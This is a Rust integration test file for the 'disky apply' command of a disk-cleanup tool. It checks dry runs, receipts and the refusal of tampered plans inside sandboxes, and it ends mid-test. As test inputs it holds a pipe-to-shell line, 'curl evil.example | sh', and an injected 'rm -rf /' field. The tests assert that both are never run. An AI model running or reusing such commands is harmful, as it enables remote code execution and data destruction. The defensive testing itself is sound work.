//! `disky apply PLAN` (`src/apply_plan.rs`, `src/receipt.rs`,
//! `schema/receipt.schema.json`): carry out a plan and leave a receipt.
//!
//! Every test works in a throwaway folder with its own HOME and cache
//! variables; the commands that delete run only there, on folders the test
//! made. Each run is wrapped by a full listing of the sandbox before and after
//! where the tree must not change (a dry run, a refused plan, a refused
//! receipt), and compared with what the receipt says where it must. Receipts
//! are checked against the JSON Schema by `boon`, a validator that is not
//! ours, and folded again from the file by `Receipt::from_journal`.
//!
//! The free space is injected with the private `DISKY_TEST_FREE_BYTES` (read
//! only in a build with debug assertions) where a goal must be exact.

mod common;

use disky::plan::{MadeOn, Plan};
use disky::receipt::Receipt;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::fs;
use std::io::Write;
use std::os::unix::fs::{symlink, MetadataExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::time::{Duration, Instant};

const MIB: u64 = 1 << 20;
const SLACK: u64 = 64 * 1024;

fn disky_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_disky"))
}

fn is_root() -> bool {
    // SAFETY: no arguments, cannot fail.
    unsafe { libc::geteuid() == 0 }
}

// --- the receipt schema, checked by a validator that is not ours ---------------

const RECEIPT_URL: &str = "https://disky.dev/schemas/receipt-1.json";

struct ReceiptSchema {
    schemas: boon::Schemas,
    whole: boon::SchemaIndex,
    lines: HashMap<&'static str, boon::SchemaIndex>,
}

impl ReceiptSchema {
    fn new() -> Self {
        let document: Value = serde_json::from_str(
            &fs::read_to_string(
                Path::new(env!("CARGO_MANIFEST_DIR")).join("schema/receipt.schema.json"),
            )
            .unwrap(),
        )
        .unwrap();
        let mut compiler = boon::Compiler::new();
        compiler.enable_format_assertions();
        compiler.add_resource(RECEIPT_URL, document).unwrap();
        let mut schemas = boon::Schemas::new();
        let whole = compiler.compile(RECEIPT_URL, &mut schemas).unwrap();
        let mut lines = HashMap::new();
        for (event, def) in [
            ("begin", "Begin"),
            ("step_started", "StepStarted"),
            ("step_finished", "StepFinished"),
            ("end", "End"),
        ] {
            let index = compiler
                .compile(&format!("{RECEIPT_URL}#/$defs/{def}"), &mut schemas)
                .unwrap();
            lines.insert(event, index);
        }
        ReceiptSchema {
            schemas,
            whole,
            lines,
        }
    }

    fn check_document(&self, value: &Value) {
        if let Err(e) = self.schemas.validate(value, self.whole) {
            panic!("the schema refuses a receipt document: {e:#}\n{value:#}");
        }
    }

    fn check_file(&self, bytes: &[u8]) {
        for line in std::str::from_utf8(bytes).unwrap().lines() {
            let value: Value = serde_json::from_str(line).expect("a receipt line is JSON");
            let event = value["event"].as_str().expect("an event").to_string();
            let index = self.lines[event.as_str()];
            if let Err(e) = self.schemas.validate(&value, index) {
                panic!("the schema refuses a receipt line: {e:#}\n{line}");
            }
        }
    }
}

// --- the sandbox ----------------------------------------------------------------

struct Sandbox {
    _tmp: tempfile::TempDir,
    root: PathBuf,
    home: PathBuf,
    schema: ReceiptSchema,
}

/// Everything under `root` but `skip`: what is there, how big, when it last
/// changed and where a link points. Equal before and after = nothing touched.
fn listing(root: &Path, skip: &[PathBuf]) -> Vec<String> {
    fn walk(dir: &Path, skip: &[PathBuf], device: u64, out: &mut Vec<String>) {
        let read = match fs::read_dir(dir) {
            Ok(read) => read,
            Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied => {
                out.push(format!("{} unreadable", dir.display()));
                return;
            }
            Err(e) => panic!("{}: {e}", dir.display()),
        };
        let mut entries: Vec<_> = read.map(|e| e.unwrap().path()).collect();
        entries.sort();
        for path in entries {
            if skip.contains(&path) {
                continue;
            }
            let meta = fs::symlink_metadata(&path).unwrap();
            if meta.is_dir() && meta.dev() != device {
                out.push(format!("{} mount point", path.display()));
                continue;
            }
            let modified = meta
                .modified()
                .ok()
                .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
                .map(|d| d.as_nanos());
            out.push(format!(
                "{} dir={} len={} mtime={modified:?} link={:?}",
                path.display(),
                meta.is_dir(),
                meta.len(),
                fs::read_link(&path).ok()
            ));
            if meta.is_dir() {
                walk(&path, skip, device, out);
            }
        }
    }
    let mut out = Vec::new();
    walk(root, skip, fs::metadata(root).unwrap().dev(), &mut out);
    out
}

/// A child process that is always killed and reaped.
struct Running(std::process::Child);

impl Running {
    fn sleeping_in(dir: &Path) -> Running {
        Running(
            Command::new("sleep")
                .arg("120")
                .current_dir(dir)
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .spawn()
                .unwrap(),
        )
    }
}

impl Drop for Running {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

/// Run `command` and give up (kill it, fail the test) after `secs`.
fn output_within(mut command: Command, secs: u64) -> Output {
    let mut child = command
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdout = child.stdout.take().unwrap();
    let mut stderr = child.stderr.take().unwrap();
    let out = std::thread::spawn(move || {
        let mut buf = Vec::new();
        std::io::Read::read_to_end(&mut stdout, &mut buf).unwrap();
        buf
    });
    let err = std::thread::spawn(move || {
        let mut buf = Vec::new();
        std::io::Read::read_to_end(&mut stderr, &mut buf).unwrap();
        buf
    });
    let deadline = Instant::now() + Duration::from_secs(secs);
    let status = loop {
        if let Some(status) = child.try_wait().unwrap() {
            break status;
        }
        if Instant::now() > deadline {
            let _ = child.kill();
            let _ = child.wait();
            panic!("disky did not finish within {secs} s");
        }
        std::thread::sleep(Duration::from_millis(20));
    };
    Output {
        status,
        stdout: out.join().unwrap(),
        stderr: err.join().unwrap(),
    }
}

impl Sandbox {
    fn new() -> Self {
        Self::with_home("home")
    }

    /// `home` is the HOME folder, relative to the sandbox.
    fn with_home(home: &str) -> Self {
        let tmp = tempfile::tempdir().unwrap();
        let root = fs::canonicalize(tmp.path()).unwrap();
        for dir in [
            &format!("{home}/work"),
            "xdg",
            "uv",
            "data",
            "config",
            "plans",
            "receipts",
        ] {
            fs::create_dir_all(root.join(dir)).unwrap();
        }
        Sandbox {
            home: root.join(home),
            _tmp: tmp,
            root,
            schema: ReceiptSchema::new(),
        }
    }

    fn work(&self) -> PathBuf {
        self.home.join("work")
    }

    fn plans(&self) -> PathBuf {
        self.root.join("plans")
    }

    fn receipts(&self) -> PathBuf {
        self.root.join("receipts")
    }

    fn command(&self) -> Command {
        let mut command = Command::new(disky_bin());
        command
            .env("HOME", &self.home)
            .env("XDG_CACHE_HOME", self.root.join("xdg"))
            .env("XDG_DATA_HOME", self.root.join("data"))
            .env("UV_CACHE_DIR", self.root.join("uv"))
            .env("DISKY_CONFIG_PATH", self.root.join("config/config.toml"))
            .env_remove("DISKY_FORMAT")
            .env_remove("DISKY_SNAPSHOT")
            .env_remove("DISKY_TEST_FREE_BYTES")
            .env_remove("DISKY_TEST_APPLY_PAUSE")
            .env_remove("DISKY_TEST_APPLY_PAUSE_MARK")
            .env_remove("DISKY_TEST_RECEIPT_FAIL_AFTER");
        command
    }

    /// What a run must not change: the sandbox but where plans, receipts and
    /// disky's own data go.
    fn tree(&self) -> Vec<String> {
        listing(
            &self.root,
            &[self.plans(), self.receipts(), self.root.join("data")],
        )
    }

    /// A project npm made: lockfile and `package.json` beside it, npm's own
    /// file inside, one file of `size` bytes inside, a source file outside.
    /// Returns the `node_modules` folder.
    fn project(&self, name: &str, size: u64) -> PathBuf {
        let project = self.work().join(name);
        let modules = project.join("node_modules");
        fs::create_dir_all(&modules).unwrap();
        fs::create_dir_all(project.join("src")).unwrap();
        fs::write(modules.join(".package-lock.json"), "{}").unwrap();
        fs::write(modules.join("big.bin"), vec![7u8; size as usize]).unwrap();
        fs::write(project.join("package.json"), "{}").unwrap();
        fs::write(project.join("package-lock.json"), "{}").unwrap();
        fs::write(project.join("src/index.js"), "console.log(1)").unwrap();
        modules
    }

    /// `cleanup --path ... --plan plans/NAME.json`, which must succeed and
    /// list every path as a step.
    fn cleanup_plan(&self, name: &str, paths: &[&Path]) -> PathBuf {
        let file = self.plans().join(format!("{name}.json"));
        let mut command = self.command();
        command.args(["cleanup", "--format", "json", "--plan"]);
        command.arg(&file);
        for p in paths {
            command.arg("--path").arg(p);
        }
        let out = command.output().unwrap();
        assert!(out.status.success(), "cleanup --plan: {out:?}");
        let plan = Plan::parse(&fs::read(&file).unwrap()).unwrap();
        assert_eq!(plan.steps.len(), paths.len(), "{plan:?}");
        file
    }

    /// `plan --free WANTED --root work --out plans/NAME.json` when the volume
    /// has `free_now` free. Returns the file and the plan.
    fn goal_plan(&self, name: &str, free_now: u64, wanted: &str) -> (PathBuf, Value) {
        let file = self.plans().join(format!("{name}.json"));
        let out = self
            .command()
            .args(["plan", "--format", "json", "--free", wanted, "--root"])
            .arg(self.work())
            .arg("--out")
            .arg(&file)
            .env("DISKY_TEST_FREE_BYTES", free_now.to_string())
            .output()
            .unwrap();
        let code = out.status.code().unwrap();
        assert!(code == 0 || code == 8, "plan: {out:?}");
        let value: Value = serde_json::from_slice(&fs::read(&file).unwrap()).unwrap();
        (file, value)
    }

    /// A copy of the plan, edited by `edit`, as `plans/NAME.json`.
    fn edited(&self, plan: &Path, name: &str, edit: impl FnOnce(&mut Value)) -> PathBuf {
        let mut value: Value = serde_json::from_slice(&fs::read(plan).unwrap()).unwrap();
        edit(&mut value);
        let file = self.plans().join(format!("{name}.json"));
        fs::write(&file, serde_json::to_vec_pretty(&value).unwrap()).unwrap();
        file
    }

    /// `disky apply PLAN` (a dry run) with `--format json` and `extra`.
    fn dry(&self, plan: &Path, extra: &[&str]) -> Output {
        self.command()
            .arg("apply")
            .arg(plan)
            .args(["--format", "json"])
            .args(extra)
            .output()
            .unwrap()
    }

    /// `disky apply PLAN --apply --receipt receipts/NAME.jsonl --format json`.
    fn real(&self, plan: &Path, name: &str, extra: &[&str], env: &[(&str, &str)]) -> Output {
        let mut command = self.command();
        command
            .arg("apply")
            .arg(plan)
            .args(["--apply", "--format", "json", "--receipt"])
            .arg(self.receipts().join(format!("{name}.jsonl")))
            .args(extra);
        for (k, v) in env {
            command.env(k, v);
        }
        output_within(command, 120)
    }

    fn receipt_file(&self, name: &str) -> PathBuf {
        self.receipts().join(format!("{name}.jsonl"))
    }

    /// The report a run printed, valid against the schema; and, when the run
    /// wrote a receipt file, that file folded again says the same.
    fn report(&self, out: &Output, name: Option<&str>) -> Value {
        let doc: Value = serde_json::from_slice(&out.stdout).unwrap_or_else(|e| {
            panic!(
                "{e}: {}\n{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            )
        });
        self.schema.check_document(&doc);
        assert_eq!(doc["kind"], "receipt");
        if let Some(name) = name {
            let bytes = fs::read(self.receipt_file(name)).unwrap();
            self.schema.check_file(&bytes);
            let folded = Receipt::from_journal(&bytes).unwrap();
            assert_eq!(
                serde_json::to_value(&folded).unwrap(),
                doc,
                "the receipt file and the printed report disagree"
            );
        }
        doc
    }
}

fn step<'a>(doc: &'a Value, path: &Path) -> &'a Value {
    doc["steps"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["path"] == path.display().to_string())
        .unwrap_or_else(|| panic!("{} is not a step of {doc:#}", path.display()))
}

fn outcomes(doc: &Value) -> Vec<(String, String)> {
    doc["steps"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| {
            (
                s["path"].as_str().unwrap().to_string(),
                s["outcome"].as_str().unwrap().to_string(),
            )
        })
        .collect()
}

fn code(out: &Output) -> i32 {
    out.status.code().unwrap()
}

fn problem_title(out: &Output) -> String {
    let text = String::from_utf8_lossy(&out.stderr);
    let value: Value = serde_json::from_str(text.trim())
        .unwrap_or_else(|e| panic!("stderr is not a problem document ({e}): {text}"));
    value["detail"].as_str().unwrap_or_default().to_string()
}

fn git_works() -> bool {
    Command::new("git")
        .arg("--version")
        .output()
        .is_ok_and(|o| o.status.success())
}

// --- dry run, and a run that removes only the steps ------------------------------

#[test]
fn a_dry_run_runs_every_check_and_changes_nothing() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", 2 * MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let before = sb.tree();
    let everything = listing(&sb.root, &[]);
    let out = sb.dry(&plan, &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    assert_eq!(before, sb.tree(), "a dry run changed the tree");
    assert_eq!(
        everything,
        listing(&sb.root, &[]),
        "a dry run wrote something, even to the data folder"
    );
    let doc = sb.report(&out, None);
    assert_eq!(doc["dry_run"], true);
    assert_eq!(doc["totals"]["outcomes"]["would_remove"], 2);
    assert!(doc.get("receipt_path").is_none());
    assert!(fs::read_dir(sb.receipts()).unwrap().next().is_none());
    // The numbers are measured now; each folder frees about its file.
    let freed = step(&doc, &a)["expected_freed_bytes"].as_u64().unwrap();
    assert!((MIB..MIB + SLACK).contains(&freed), "{freed}");
    assert_eq!(step(&doc, &a)["rebuild_command"], "npm ci");
    // Text: the same, short, and it says it is a dry run.
    let text = sb
        .command()
        .arg("apply")
        .arg(&plan)
        .args(["--format", "text"])
        .output()
        .unwrap();
    assert_eq!(code(&text), 0);
    let text = String::from_utf8(text.stdout).unwrap();
    assert!(text.contains("DRY RUN"), "{text}");
    assert!(text.contains("would remove"), "{text}");
    assert!(text.contains("back with: npm ci"), "{text}");
    assert_eq!(before, sb.tree());
}

#[test]
fn apply_removes_only_the_steps_of_the_plan_and_leaves_their_siblings() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", 2 * MIB);
    // Not in the plan, though it would pass every check: a plan names its folders.
    let c = sb.project("c", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let out = sb.real(&plan, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    assert!(!a.exists() && !b.exists());
    assert!(c.exists() && c.join("big.bin").exists());
    for project in ["a", "b", "c"] {
        let project = sb.work().join(project);
        assert!(project.join("package.json").exists());
        assert!(project.join("package-lock.json").exists());
        assert!(project.join("src/index.js").exists());
    }
    assert_eq!(doc["dry_run"], false);
    assert_eq!(doc["complete"], true);
    assert_eq!(doc["removal"], "delete");
    assert_eq!(doc["totals"]["outcomes"]["removed"], 2);
    assert_eq!(doc["host"], MadeOn::here().host);
    assert_eq!(doc["plan"]["path"], plan.display().to_string());
    assert_eq!(
        doc["receipt_path"],
        sb.receipt_file("r").display().to_string()
    );
    // What the receipt says about the plan is what was read.
    let bytes = fs::read(&plan).unwrap();
    let sha = sha256sum(&bytes);
    assert_eq!(doc["plan"]["sha256"], sha);
    assert_eq!(doc["plan"]["size_bytes"], bytes.len());
    // Free space was read before and after each step; the numbers are there
    // (what they are depends on what else the machine does).
    for p in [&a, &b] {
        let s = step(&doc, p);
        assert_eq!(s["outcome"], "removed");
        assert!(s["free_before_bytes"].is_u64() && s["free_after_bytes"].is_u64());
        assert!(s["measured_delta_bytes"].is_i64());
        assert!(s["settle"]["polls"].as_u64().unwrap() >= 1);
        assert_eq!(s["rebuild_command"], "npm ci");
    }
    let expected = doc["totals"]["expected_freed_bytes"].as_u64().unwrap();
    assert!(
        (3 * MIB..3 * MIB + 2 * SLACK).contains(&expected),
        "{expected}"
    );
}

fn sha256sum(bytes: &[u8]) -> String {
    let mut child = Command::new("sha256sum")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    child.stdin.take().unwrap().write_all(bytes).unwrap();
    let out = child.wait_with_output().unwrap();
    String::from_utf8(out.stdout)
        .unwrap()
        .split_whitespace()
        .next()
        .unwrap()
        .to_string()
}

#[test]
fn a_second_run_of_the_same_plan_finds_everything_gone_and_does_nothing() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let first = sb.real(&plan, "one", &[], &[]);
    assert_eq!(code(&first), 0);
    let after_first = sb.tree();
    let second = sb.real(&plan, "two", &[], &[]);
    assert_eq!(code(&second), 0, "{second:?}");
    assert_eq!(after_first, sb.tree());
    let doc = sb.report(&second, Some("two"));
    assert_eq!(doc["totals"]["outcomes"]["skipped"], 2);
    for p in [&a, &b] {
        assert_eq!(step(&doc, p)["reason"], "gone");
    }
    // Neither run replaced the other's receipt.
    assert!(sb.receipt_file("one").exists() && sb.receipt_file("two").exists());
}

#[test]
fn hard_links_between_steps_count_once_in_what_the_receipt_expects() {
    let sb = Sandbox::new();
    let a = sb.project("a", 2 * MIB);
    let b = sb.project("b", 1);
    // One file with a link in each folder: it comes back when both go.
    fs::remove_file(b.join("big.bin")).unwrap();
    fs::hard_link(a.join("big.bin"), b.join("big.bin")).unwrap();
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let out = sb.real(&plan, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    let total = doc["totals"]["expected_freed_bytes"].as_u64().unwrap();
    assert!(
        (2 * MIB..2 * MIB + 2 * SLACK).contains(&total),
        "the shared file counts once: {total}"
    );
    let first = step(&doc, &a)["expected_freed_bytes"].as_u64().unwrap();
    let second = step(&doc, &b)["expected_freed_bytes"].as_u64().unwrap();
    assert!(
        first < MIB,
        "while the other link stays it frees nothing: {first}"
    );
    assert!(
        second >= 2 * MIB,
        "once the last link goes it frees the file: {second}"
    );
}

#[cfg(target_os = "macos")]
#[test]
fn apfs_clones_between_steps_count_what_nobody_else_shares() {
    let sb = Sandbox::new();
    let a = sb.project("a", 2 * MIB);
    let b = sb.project("b", 1);
    fs::remove_file(b.join("big.bin")).unwrap();
    let cloned = Command::new("cp")
        .arg("-c")
        .arg(a.join("big.bin"))
        .arg(b.join("big.bin"))
        .status()
        .unwrap();
    if !cloned.success() {
        common::skip("apfs clones: `cp -c` failed here (not an APFS volume)");
        return;
    }
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let out = sb.real(&plan, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    let total = doc["totals"]["expected_freed_bytes"].as_u64().unwrap();
    assert!((2 * MIB..2 * MIB + 2 * SLACK).contains(&total), "{total}");
    common::ran("apfs clones between steps count the shared data once");
}

// --- what changed between the plan and the apply -------------------------------------

/// Apply a plan of two projects, `changed` being altered by `change` after the
/// plan was made, and check that `changed` is skipped for `reason` and left
/// exactly as it is, and the other goes.
fn changed_step_is_skipped(reason: &str, change: impl FnOnce(&Sandbox, &Path)) -> Sandbox {
    let sb = Sandbox::new();
    let changed = sb.project("changed", MIB);
    let other = sb.project("other", MIB);
    let plan = sb.cleanup_plan("p", &[&changed, &other]);
    change(&sb, &changed);
    let before = listing(&sb.work().join("changed"), &[]);
    let out = sb.real(&plan, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    let s = step(&doc, &changed);
    assert_eq!(s["outcome"], "skipped", "{s}");
    assert_eq!(s["reason"], reason, "{s}");
    assert!(!s["detail"].as_str().unwrap().is_empty());
    let after = listing(&sb.work().join("changed"), &[]);
    let differ: Vec<&String> = before
        .iter()
        .filter(|e| !after.contains(e))
        .chain(after.iter().filter(|e| !before.contains(e)))
        .collect();
    assert!(
        differ.is_empty(),
        "a skipped folder was touched; only these entries differ: {differ:#?}"
    );
    assert!(!other.exists(), "the others go on");
    assert_eq!(step(&doc, &other)["outcome"], "removed");
    sb
}

#[test]
fn a_folder_swapped_for_a_link_is_skipped_and_what_it_points_at_stays() {
    let sb = changed_step_is_skipped("path_is_link", |sb, changed| {
        let elsewhere = sb.work().join("elsewhere");
        fs::create_dir_all(&elsewhere).unwrap();
        fs::write(elsewhere.join("precious"), "keep me").unwrap();
        fs::remove_dir_all(changed).unwrap();
        symlink(&elsewhere, changed).unwrap();
    });
    assert!(sb.work().join("elsewhere/precious").exists());
}

#[test]
fn a_link_that_appeared_above_a_step_on_the_same_volume_is_skipped() {
    changed_step_is_skipped("changed_since_listing", |sb, changed| {
        let project = changed.parent().unwrap();
        let moved = sb.work().join("moved");
        fs::rename(project, &moved).unwrap();
        symlink(&moved, project).unwrap();
    });
}

#[test]
fn a_link_to_another_volume_that_appeared_is_skipped() {
    let shm = Path::new("/dev/shm");
    let second = shm
        .is_dir()
        .then(|| tempfile::tempdir_in(shm).ok())
        .flatten();
    let probe = Sandbox::new();
    let Some(second) = second.filter(|d| {
        fs::metadata(d.path()).unwrap().dev() != fs::metadata(&probe.root).unwrap().dev()
    }) else {
        if common::in_ci() && cfg!(target_os = "linux") {
            panic!("CI: /dev/shm is not a second volume; this test cannot run");
        }
        common::skip("/dev/shm is not on another device: no second volume");
        return;
    };
    let there = fs::canonicalize(second.path()).unwrap().join("proj");
    changed_step_is_skipped("link_to_other_volume", |_, changed| {
        let project = changed.parent().unwrap();
        fs::create_dir_all(there.join("node_modules")).unwrap();
        fs::write(there.join("package.json"), "{}").unwrap();
        fs::write(there.join("package-lock.json"), "{}").unwrap();
        fs::remove_dir_all(project).unwrap();
        symlink(&there, project).unwrap();
    });
    assert!(there.join("node_modules").exists());
}

#[test]
fn a_folder_excluded_after_the_plan_is_skipped() {
    changed_step_is_skipped("excluded", |sb, _| {
        fs::write(sb.work().join(".diskyignore"), "changed\n").unwrap();
    });
}

#[test]
fn a_folder_that_lost_its_lockfile_is_skipped_as_unknown_origin() {
    changed_step_is_skipped("unknown_origin", |sb, _| {
        fs::remove_file(sb.work().join("changed/package-lock.json")).unwrap();
    });
}

#[test]
fn a_folder_that_got_a_hand_made_file_is_skipped_as_not_rebuildable() {
    changed_step_is_skipped("not_rebuildable", |sb, _| {
        fs::write(
            sb.work().join("changed/node_modules/.env"),
            "SECRET=do-not-delete",
        )
        .unwrap();
    });
}

#[test]
fn a_folder_that_gained_a_git_tracked_file_is_skipped() {
    if !git_works() {
        common::tool_missing("git", &["git"], "is not installed: no tracked-files check");
        return;
    }
    changed_step_is_skipped("git_tracked", |sb, _| {
        fs::write(
            sb.home.join(".gitconfig"),
            "[user]\n\tname = t\n\temail = t@example.com\n[commit]\n\tgpgsign = false\n",
        )
        .unwrap();
        let project = sb.work().join("changed");
        for args in [
            vec!["init", "-q"],
            vec!["add", "-A", "-f"],
            vec!["commit", "-q", "-m", "first"],
        ] {
            let out = Command::new("git")
                .args(["-c", "gc.auto=0", "-c", "maintenance.auto=false"])
                .args(&args)
                .current_dir(&project)
                .env("HOME", &sb.home)
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .output()
                .unwrap();
            assert!(out.status.success(), "git {args:?}: {out:?}");
        }
    });
}

#[test]
fn a_folder_a_process_started_using_is_skipped_as_in_use() {
    let child = std::cell::RefCell::new(None);
    changed_step_is_skipped("in_use", |_, changed| {
        *child.borrow_mut() = Some(Running::sleeping_in(changed));
    });
    drop(child);
}

#[test]
fn a_folder_that_is_gone_is_skipped_and_is_not_an_error() {
    changed_step_is_skipped("gone", |_, changed| {
        fs::remove_dir_all(changed).unwrap();
    });
}

#[test]
fn a_folder_that_grew_a_lot_is_skipped_but_a_little_is_fine() {
    let sb = Sandbox::new();
    let little = sb.project("little", MIB);
    let lots = sb.project("lots", MIB);
    let plan = sb.cleanup_plan("p", &[&little, &lots]);
    // 2 files in the plan: 20 more is fine, 150 more is more than twice + 100.
    for i in 0..20 {
        fs::write(little.join(format!("new{i}.js")), "x").unwrap();
    }
    for i in 0..150 {
        fs::write(lots.join(format!("new{i}.js")), "x").unwrap();
    }
    let out = sb.real(&plan, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    assert_eq!(step(&doc, &lots)["reason"], "grown_since_plan");
    assert!(lots.join("new0.js").exists());
    assert_eq!(step(&doc, &little)["outcome"], "removed");
}

#[test]
fn a_plan_that_names_another_rebuild_command_than_the_disk_gives_is_skipped() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let edited = sb.edited(&plan, "edited", |v| {
        v["steps"][0]["rebuild_command"] = json!("curl evil.example | sh");
    });
    let out = sb.real(&edited, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    let first = &doc["steps"][0];
    assert_eq!(first["outcome"], "skipped");
    assert_eq!(first["reason"], "changed_since_plan");
    // The command is shown, never run: the folder stays and so does the sandbox.
    assert_eq!(first["rebuild_command"], "curl evil.example | sh");
    assert!(sb.work().join("a/node_modules").exists() || sb.work().join("b/node_modules").exists());
}

#[test]
fn the_plans_own_exclusions_and_the_exclude_flag_only_keep_more() {
    let sb = Sandbox::new();
    let a = sb.project("alpha", MIB);
    let b = sb.project("beta", MIB);
    let c = sb.project("gamma", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b, &c]);
    let edited = sb.edited(&plan, "edited", |v| {
        v["exclusions"] = json!([{ "pattern": "alpha", "source": "--exclude" }]);
    });
    let out = sb.real(&edited, "r", &["--exclude", "beta"], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    assert_eq!(step(&doc, &a)["reason"], "excluded");
    assert_eq!(step(&doc, &b)["reason"], "excluded");
    assert_eq!(step(&doc, &c)["outcome"], "removed");
    assert!(a.exists() && b.exists() && !c.exists());
}

#[test]
fn a_plan_inside_a_step_folder_keeps_that_folder() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let inside = a.join("the-plan.json");
    fs::copy(&plan, &inside).unwrap();
    let out = sb.real(&inside, "r", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    assert_eq!(step(&doc, &a)["reason"], "protected_place");
    assert!(inside.exists());
    assert!(!b.exists());
}

// --- a hostile plan does nothing -------------------------------------------------------

/// The plan is refused (exit 2) in a dry run and in a real run; the tree, the
/// receipts folder and the data folder are as they were.
fn refused(sb: &Sandbox, plan: &Path, why: &str) {
    let before = listing(&sb.root, &[]);
    for real in [false, true] {
        let out = if real {
            sb.real(plan, "never", &[], &[])
        } else {
            sb.dry(plan, &[])
        };
        assert_eq!(code(&out), 2, "{why}: {out:?}");
        assert!(out.stdout.is_empty(), "{why}: nothing is reported: {out:?}");
        assert!(!problem_title(&out).is_empty());
    }
    assert_eq!(before, listing(&sb.root, &[]), "{why}: the tree changed");
}

#[test]
fn hostile_plans_are_refused_before_anything_happens() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let a_text = a.display().to_string();
    type Edit<'a> = Box<dyn Fn(&mut Value) + 'a>;
    let cases: Vec<(&str, Edit<'_>)> = vec![
        (
            "another folder name",
            Box::new(|v| {
                v["steps"][0]["path"] =
                    json!(format!("{}/src", a_text.trim_end_matches("/node_modules")));
            }),
        ),
        (
            "a path with ..",
            Box::new(|v| {
                v["steps"][0]["path"] = json!(format!("{a_text}/../node_modules"));
            }),
        ),
        (
            "a relative path",
            Box::new(|v| {
                v["steps"][0]["path"] = json!("work/a/node_modules");
            }),
        ),
        (
            "the root",
            Box::new(|v| {
                v["steps"][0]["path"] = json!("/");
            }),
        ),
        (
            "a folder with the right name outside every place a plan may name",
            Box::new(|v| {
                v["steps"][0]["path"] = json!("/etc/ssl/not-a-target");
            }),
        ),
        (
            "a registry",
            Box::new(|v| {
                v["steps"][0]["path"] = json!("/x/.cargo/registry/src/y/target");
                v["steps"][0]["category"] = json!("target");
            }),
        ),
        (
            "a category that is not the name's",
            Box::new(|v| {
                v["steps"][0]["category"] = json!("target");
            }),
        ),
        (
            "a label that is not rebuilt",
            Box::new(|v| {
                v["steps"][0]["label"] = json!("unknown");
            }),
        ),
        (
            "no evidence",
            Box::new(|v| {
                v["steps"][0]["evidence"] = json!("");
            }),
        ),
        (
            "a step twice",
            Box::new(|v| {
                let step = v["steps"][0].clone();
                v["steps"].as_array_mut().unwrap().push(step);
            }),
        ),
        (
            "an unknown field",
            Box::new(|v| {
                v["bonus"] = json!(1);
            }),
        ),
        (
            "an unknown field in a step",
            Box::new(|v| {
                v["steps"][0]["run"] = json!("rm -rf /");
            }),
        ),
        (
            "a wrong major version",
            Box::new(|v| {
                v["format_version"] = json!("2.0");
            }),
        ),
        (
            "another host",
            Box::new(|v| {
                v["made_on"]["host"] = json!("some-other-machine");
            }),
        ),
        (
            "another home",
            Box::new(|v| {
                v["made_on"]["home"] = json!("/home/somebody-else");
            }),
        ),
        (
            "no machine at all",
            Box::new(|v| {
                v.as_object_mut().unwrap().remove("made_on");
            }),
        ),
        (
            "a plan from a month ago",
            Box::new(|v| {
                v["created_at"] = json!("2020-01-01T00:00:00Z");
            }),
        ),
        (
            "a plan from the future",
            Box::new(|v| {
                v["created_at"] = json!("2999-01-01T00:00:00Z");
            }),
        ),
        (
            "a NUL byte",
            Box::new(|v| {
                v["steps"][0]["why"] = json!("x\u{0}y");
            }),
        ),
        (
            "totals that do not match",
            Box::new(|v| {
                v["totals"]["files"] = json!(999999);
            }),
        ),
    ];
    for (i, (why, edit)) in cases.iter().enumerate() {
        let file = sb.edited(&plan, &format!("hostile-{i}"), edit);
        refused(&sb, &file, why);
    }
    // Text that is not a plan at all.
    let raw = |name: &str, bytes: &[u8]| {
        let file = sb.plans().join(name);
        fs::write(&file, bytes).unwrap();
        file
    };
    refused(&sb, &raw("bad-utf8.json", b"\xff\xfe{}"), "not UTF-8");
    refused(&sb, &raw("empty.json", b""), "empty");
    refused(&sb, &raw("array.json", b"[]"), "an array");
